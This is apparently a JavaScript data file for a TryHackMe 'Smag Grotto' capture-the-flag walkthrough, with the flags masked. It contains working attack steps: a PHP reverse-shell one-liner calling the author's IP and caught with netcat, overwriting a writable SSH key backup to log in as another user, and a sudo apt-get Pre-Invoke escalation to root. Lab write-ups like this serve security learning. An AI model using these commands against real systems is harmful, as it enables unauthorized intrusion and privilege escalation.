// Smag Grotto (TryHackMe). Both flags are masked in text. The pcap password is blurred in pcap.webp. IPs are left as they were.
import { term, fig, why, step } from "../helpers.mjs";

const KR = {};                                                                                   // my machine
const S = { who: "shell", user: "www-data", host: "smag", cwd: "/tmp", title: "shell — www-data@smag" }; // reverse shell as www-data
const J = { who: "shell", user: "jake", host: "smag", cwd: "~", title: "ssh — jake@smag" };            // ssh as jake
const MASK = `<span class="hl">${"&bull;".repeat(16)}</span>`;                                   // this room's flags have no THM{} wrapper

export default {
  slug: "smag-grotto",
  title: "Smag Grotto",
  platform: "TryHackMe",
  diff: "easy",
  os: "Linux",
  date: "2026-12-16",
  room: "https://tryhackme.com/room/smaggrotto",
  tools: ["nmap", "gobuster", "Wireshark", "netcat", "linpeas", "ssh-keygen", "ssh", "GTFOBins"],
  tags: ["pcap", "wireshark", "vhost", "command-injection", "reverse-shell", "ssh-keys", "sudo", "apt-get", "gtfobins"],
  path: ["nmap (SSH on 22, Apache on 80)", "hidden /mail page shares a pcap", "pcap leaks a login for development.smag.thm", "blind command form gives a shell as www-data", "writable backup of jake's public key", "ssh as jake", "sudo apt-get gives root"],
  summary: "Smag Grotto is an easy Linux box with only SSH and a web server. A hidden mail page shares a network capture that leaks a login for a development site, and its admin page runs commands blind, so I use it for a reverse shell as www-data. A backup of jake's public SSH key is writable by everyone, so I swap in my own key and log in as jake. jake can run apt-get with sudo, which gives me root.",
  description: "TryHackMe Smag Grotto walkthrough: a pcap from a hidden mail page leaks a login, a blind command form gives a reverse shell, a writable SSH key backup gets me in as jake, and sudo apt-get gives root.",
  banner: "/images/smag-grotto/thumb.webp",
  sections: [
    { id: "recon", h: "Recon: map of the box", body:
      step(1, "Scan the ports",
        term({ ...KR, cmds: ["nmap -sVC -Pn -T4 10.49.146.255"], mark: ["22/tcp open", "80/tcp open"], out:
`Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-15 03:00 +0300
Nmap scan report for 10.49.146.255
Host is up (0.052s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.8 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   2048 74:e0:e1:b4:05:85:6a:15:68:7e:16:da:f2:c7:6b:ee (RSA)
|   256 bd:43:62:b9:a1:86:51:36:f8:c7:df:f9:0f:63:8f:a3 (ECDSA)
|_  256 f9:e7:da:07:8f:10:af:97:0b:32:87:c9:32:d7:1b:76 (ED25519)
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-title: Smag
|_http-server-header: Apache/2.4.18 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel` }) +
        "<p>Only SSH (22) and an Apache web server (80) are open. With no SSH login yet, the web server is the way in.</p>")
    },

    { id: "q1", h: "Q1. What is the user flag?", body:
      step(1, "Open the website",
        "<p>Port 80 from the recon scan serves a site. I map <code>smag.thm</code> to the box IP in <code>/etc/hosts</code> and open it.</p>" +
        fig("/images/smag-grotto/home.webp", "The home page is only a placeholder with nothing to click.")) +

      step(2, "Look for hidden paths",
        term({ ...KR, cmds: ["gobuster dir -u http://smag.thm -w /usr/share/wordlists/dirb/common.txt"], mark: ["mail "], out:
`...
.hta                 (Status: 403) [Size: 273]
.htpasswd            (Status: 403) [Size: 273]
.htaccess            (Status: 403) [Size: 273]
index.php            (Status: 200) [Size: 402]
mail                 (Status: 301) [Size: 303] [--&gt; http://smag.thm/mail/]
server-status        (Status: 403) [Size: 273]
Progress: 4613 / 4613 (100.00%)
...` }) +
        "<p><code>/mail</code> is the only new page. <code>index.php</code> also tells me the site runs PHP, which helps later.</p>") +

      step(3, "Read the mail page",
        fig("/images/smag-grotto/mail.webp", "Three emails about a network migration. The first one attaches a pcap.")) +

      step(4, "Open the pcap in Wireshark",
        "<p>I download <code>dHJhY2Uy.pcap</code> from the first email and follow its HTTP stream.</p>" +
        fig("/images/smag-grotto/pcap.webp", "A POST to /login.php on development.smag.thm, with the login in clear text (password blurred here).")) +

      step(5, "Add the new host",
        "<p><code>development.smag.thm</code> is a second site on the same server, so I add it next to <code>smag.thm</code>.</p>" +
        term({ ...KR, title: "nano — /etc/hosts (after)", mark: [3], out:
`127.0.0.1       localhost
...
10.49.146.255    smag.thm development.smag.thm` })) +

      step(6, "Browse the development site",
        fig("/images/smag-grotto/dev-index.webp", "Directory listing is on: admin.php and login.php.")) +

      step(7, "Log in with the leaked login",
        "<p>I log in at <code>login.php</code> with the <code>helpdesk</code> user and password from the pcap.</p>" +
        fig("/images/smag-grotto/admin.webp", "After the login I land on admin.php, a form that runs commands.") +
        "<p>Commands I send here run, but the page never shows their output.</p>") +

      step(8, "Send a reverse shell",
        "<p>The form runs commands blind, so I make the box call back to me. The site runs PHP, so I take a PHP one-liner from revshells.com with my VPN IP and port <code>5555</code>, start the listener (next step), then press SEND.</p>" +
        term({ who: "panel", cmds: [`php -r '$sock=fsockopen("192.168.137.189",5555);exec("bash &lt;&amp;3 &gt;&amp;3 2&gt;&amp;3");'`] }) +
        why("<code>fsockopen</code> opens a TCP connection to my listener, and it becomes file descriptor 3. <code>exec</code> then starts bash with its input, output and errors all sent through that socket, so I control bash over the network.")) +

      step(9, "Catch the shell",
        term({ ...KR, title: "nc — reverse shell", cmds: ["nc -lvnp 5555"], mark: ["connect to", "Permission denied"], out:
`listening on [any] 5555 ...
connect to [192.168.137.189] from (UNKNOWN) [10.49.146.255] 47258
whoami
www-data
cd /home
ls
jake
cd jake
ls
user.txt
cat user.txt
cat: user.txt: Permission denied` }) +
        "<p>I am <code>www-data</code>. The user flag is in jake's home, but only jake can read it, so I need to become jake.</p>") +

      step(10, "Serve linpeas from my machine",
        term({ ...KR, cmds: [{ c: "ls", out: "dHJhY2Uy.pcap  linpeas2.sh" }, { c: "python3 -m http.server 9000", out: "Serving HTTP on 0.0.0.0 port 9000 (http://0.0.0.0:9000/) ..." }] })) +

      step(11, "Download linpeas on the target",
        "<p>I work from <code>/tmp</code> because www-data can write there.</p>" +
        term({ ...S, cmds: [
          { c: "wget http://192.168.137.189:9000/linpeas2.sh", out:
`--2026-12-15 11:44:57--  http://192.168.137.189:9000/linpeas2.sh
Connecting to 192.168.137.189:9000... connected.
HTTP request sent, awaiting response... 200 OK
Length: 1835309 (1.8M) [application/x-sh]
Saving to: 'linpeas2.sh'
...
2026-12-15 11:44:58 (4.62 MB/s) - 'linpeas2.sh' saved [1835309/1835309]` },
          { c: "chmod +x linpeas2.sh" },
          { c: "ls -l linpeas2.sh", out: "-rwxr-xr-x 1 www-data www-data 1835309 Dec 14 17:21 linpeas2.sh" }] })) +

      step(12, "Run linpeas",
        "<p>I run <code>linpeas2.sh</code>. Only the part of its output that matters is shown here.</p>" +
        term({ ...S, title: "shell — www-data@smag (linpeas output)", wrap: true, mark: ["/opt/.backups/jake_id_rsa.pub.backup"], out:
`...
╔══════════╣ Interesting writable files owned by me or writable by everyone (not in Home) (max 200) (T1574.009,T1574.010)
╚ https://book.hacktricks.wiki/en/linux-hardening/linux-basics/linux-privilege-escalation/index.html#writable-files
/opt/.backups/jake_id_rsa.pub.backup
/run/lock
/run/lock/apache2
/tmp
/tmp/.ICE-unix
/tmp/.Test-unix
/tmp/.X11-unix
/tmp/.XIM-unix
/tmp/.font-unix
#)You_can_write_even_more_files_inside_last_directory` }) +
        "<p>A backup of jake's public SSH key is writable by everyone.</p>") +

      step(13, "Read the backup",
        term({ ...S, cwd: "/opt/.backups", wrap: true, cmds: [{ c: "cat jake_id_rsa.pub.backup", out: "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQC5HGAnm2nNgzDW9OPAZ9dP0tZbvNrIJWa/ ... 5whaJiqPIfPfvEHbT4m5ZsSaXuDmKercFeRDs= kali@kali" }] }) +
        "<p>It is one public key line (cut short here). If I put my own public key here, it can stand in for jake's.</p>" +
        why("SSH lets a user in when their public key is listed in <code>~/.ssh/authorized_keys</code>. Something on the box copies this backup into jake's <code>authorized_keys</code>, so a public key I write here becomes a key that opens jake's account. I did not check how the copy is scheduled; the login working later shows it happens.")) +

      step(14, "Make my own key pair",
        term({ ...S, cwd: "/dev/shm", cmds: [{ c: "ssh-keygen", out:
`Generating public/private rsa key pair.
Enter file in which to save the key (/var/www/.ssh/id_rsa): /dev/shm/id_rsa
Enter passphrase (empty for no passphrase):
Enter same passphrase again:
Your identification has been saved in /dev/shm/id_rsa.
Your public key has been saved in /dev/shm/id_rsa.pub.
...` }] }) +
        "<p>I save the keys in <code>/dev/shm</code> and set a passphrase (it is not shown while typing). <code>id_rsa</code> is the private key and <code>id_rsa.pub</code> is the public key. <code>/dev/shm</code> lives in RAM, so the keys are gone if the box restarts.</p>") +

      step(15, "Plant my public key",
        "<p>I paste the line from my <code>id_rsa.pub</code> (cut short here) over the backup.</p>" +
        term({ ...S, cwd: "/opt/.backups", wrap: true, mark: [3], cmds: [
          { c: "echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDKgiMOXTl8VsX7AXWbarZcku51F0JGxEyMG91KnpA7 ... 0BX7LyMT+RnvRd www-data@smag' &gt; jake_id_rsa.pub.backup" },
          { c: "cat jake_id_rsa.pub.backup", out: "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDKgiMOXTl8VsX7AXWbarZcku51F0JGxEyMG91KnpA7 ... 0BX7LyMT+RnvRd www-data@smag" }] }) +
        "<p>The backup now ends in <code>www-data@smag</code>, so my key has replaced jake's.</p>") +

      step(16, "Print my private key",
        term({ ...S, cwd: "/dev/shm", cmds: [{ c: "cat id_rsa", out:
`-----BEGIN RSA PRIVATE KEY-----
Proc-Type: 4,ENCRYPTED
DEK-Info: AES-128-CBC,F8A888C77EFFDE50C14589D9E9D5658E

...
-----END RSA PRIVATE KEY-----` }] }) +
        "<p>I copy everything from the BEGIN line to the END line. The key is locked with my passphrase.</p>") +

      step(17, "Log in as jake",
        "<p>On my machine I paste the private key into <code>id_rsa</code> and make it readable only by me. The box was restarted between my sessions, so its IP is now <code>10.49.177.125</code>.</p>" +
        term({ ...KR, mark: ["Welcome to Ubuntu"], cmds: [
          { c: "touch id_rsa" },
          { c: "chmod 600 id_rsa" },
          { c: "nano id_rsa" },
          { c: "ssh -i id_rsa jake@10.49.177.125", out:
`** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
Enter passphrase for key 'id_rsa':
Welcome to Ubuntu 16.04.6 LTS (GNU/Linux 4.4.0-142-generic x86_64)
...
Last login: Fri Jun  5 10:15:15 2020` }] }) +
        "<p>I enter my passphrase and get a shell as jake, without ever knowing his password. <code>-i</code> needs the private key, and SSH ignores a key file that other users can read, which is why I run <code>chmod 600</code> first.</p>") +

      step(18, "Read the user flag",
        term({ ...J, mark: [4], cmds: [{ c: "ls", out: "user.txt" }, { c: "cat user.txt", out: MASK }] }))
    },

    { id: "q2", h: "Q2. What is the root flag?", body:
      step(1, "Check jake's sudo rights",
        "<p>I run linpeas again, now as jake. Only its sudo section is shown here.</p>" +
        term({ ...J, title: "shell — jake@smag (linpeas output)", wrap: true, mark: ["NOPASSWD"], out:
`...
╔══════════╣ Checking 'sudo -l', sudoers files, and privileged Python paths (T1548.003)
╚ https://book.hacktricks.wiki/en/linux-hardening/linux-basics/linux-privilege-escalation/index.html#sudo-and-suid
Matching Defaults entries for jake on smag:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\\:/usr/local/bin\\:/usr/sbin\\:/usr/bin\\:/sbin\\:/bin\\:/snap/bin

User jake may run the following commands on smag:
    (ALL : ALL) NOPASSWD: /usr/bin/apt-get
...` }) +
        "<p>jake can run <code>apt-get</code> as root with no password.</p>") +

      step(2, "Look up apt-get on GTFOBins",
        fig("/images/smag-grotto/gtfobins.webp", "GTFOBins: apt-get under sudo can start a shell through an APT option.")) +

      step(3, "Get a root shell",
        term({ ...J, cwd: "/", title: "root shell — smag", mark: [3, 11], cmds: [
          { c: "sudo apt-get update -o APT::Update::Pre-Invoke::=/bin/sh" },
          { c: "whoami", prompt: "#", out: "root" },
          { c: "pwd", prompt: "#", out: "/tmp" },
          { c: "cd /", prompt: "#" },
          { c: "cd root", prompt: "#" },
          { c: "ls", prompt: "#", out: "root.txt" },
          { c: "cat root.txt", prompt: "#", out: MASK }] }) +
        why("<code>-o</code> sets an APT option for this one run. <code>APT::Update::Pre-Invoke</code> is a command APT runs before it updates, so it starts <code>/bin/sh</code>. sudo started apt-get as root, and the shell keeps those rights."))
    }
  ]
};
